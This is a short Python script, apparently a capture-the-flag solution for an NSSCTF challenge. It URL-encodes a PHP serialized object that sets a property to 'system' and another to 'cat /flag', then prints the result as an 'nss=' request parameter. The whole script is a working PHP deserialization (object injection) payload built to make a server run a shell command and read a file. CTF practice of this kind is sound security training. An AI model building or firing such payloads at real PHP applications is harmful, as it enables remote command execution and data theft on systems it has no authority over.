from urllib.parse import quote

s = 'O:3:"lyh":3:{s:3:"url";s:10:"NSSCTF.com";s:2:"lt";s:6:"system";s:3:"lly";s:9:"cat /flag";}'

# 保留 / 等特殊字符不编码
encoded = quote(s, safe='')
print('nss=' + encoded)

print(encoded)